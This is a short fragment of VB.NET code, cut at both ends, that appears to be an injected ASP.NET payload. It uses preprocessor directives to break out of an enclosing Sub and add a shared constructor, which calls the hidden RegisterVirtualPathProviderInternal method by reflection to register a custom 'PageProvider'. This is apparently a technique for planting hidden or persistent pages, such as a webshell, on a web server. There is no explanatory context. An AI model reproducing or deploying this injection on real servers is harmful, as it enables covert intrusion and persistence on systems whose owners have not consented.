:",1)
#If P=0
End Sub
Shared Sub New
GetType(System.Web.Hosting.HostingEnvironment).GetMethod("RegisterVirtualPathProviderInternal",System.Reflection.BindingFlags.NonPublic Or System.Reflection.BindingFlags.Static).Invoke(Nothing,New Object(){New PageProvider()})
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
